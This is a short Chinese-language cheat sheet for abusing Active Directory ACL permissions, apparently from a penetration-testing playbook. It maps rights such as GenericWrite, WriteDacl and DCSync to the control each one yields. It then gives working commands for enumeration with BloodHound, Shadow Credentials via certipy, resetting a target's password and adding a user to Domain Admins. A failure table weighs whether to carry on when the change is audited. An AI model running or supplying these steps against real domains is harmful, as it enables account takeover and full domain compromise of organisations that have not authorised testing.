## 决策表

| 权限 | 滥用 | 得到什么 |
| --- | --- | --- |
| `GenericAll` | 改密码/写 SPN/配置 RBCD | 目标账户控制 |
| `GenericWrite` | 写 `msDS-KeyCredentialLink` | Shadow Credentials |
| `WriteDacl` | 给自己加权限 | 逐步提权 |
| `WriteOwner` | 改所有者再改 DACL | 同上 |
| `ForceChangePassword` | 重置口令 | 目标账户 |
| `AddMember` | 加组 | 组权限 |
| `DCSync` | 复制目录 | 域内哈希 |

## 最小可执行串

```bash
# 枚举 ACL（BloodHound / pywhisker / certipy）
bloodhound-python -u USER -p PASSWORD -d DOMAIN -dc DC -c All

# Shadow Credentials（对目标有 GenericWrite）
certipy shadow auto -u USER@DOMAIN -p PASSWORD -account TARGET

# 改密码（ForceChangePassword）
net rpc password TARGET 'NewPass!' -U 'DOMAIN/USER%PASSWORD' -S DC

# 加组
net rpc group addmem 'Domain Admins' USER -U 'DOMAIN/USER%PASSWORD' -S DC
```

## 判据

- `hit`：权限变更生效（能登录/能读/能改），且可复现
- 只枚举到边：`unverified`，需实际利用一条
- 记录：源对象 → 边 → 目标对象 → 结果

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 写入被拒 | 检查对象 ACL 与继承 |
| Shadow 失败 | 目标不支持 PKINIT/证书服务不可用 |
| 加组被审计 | 记录时间与告警，评估是否继续 |
| 权限链断 | 换边（WriteDacl/WriteOwner） |
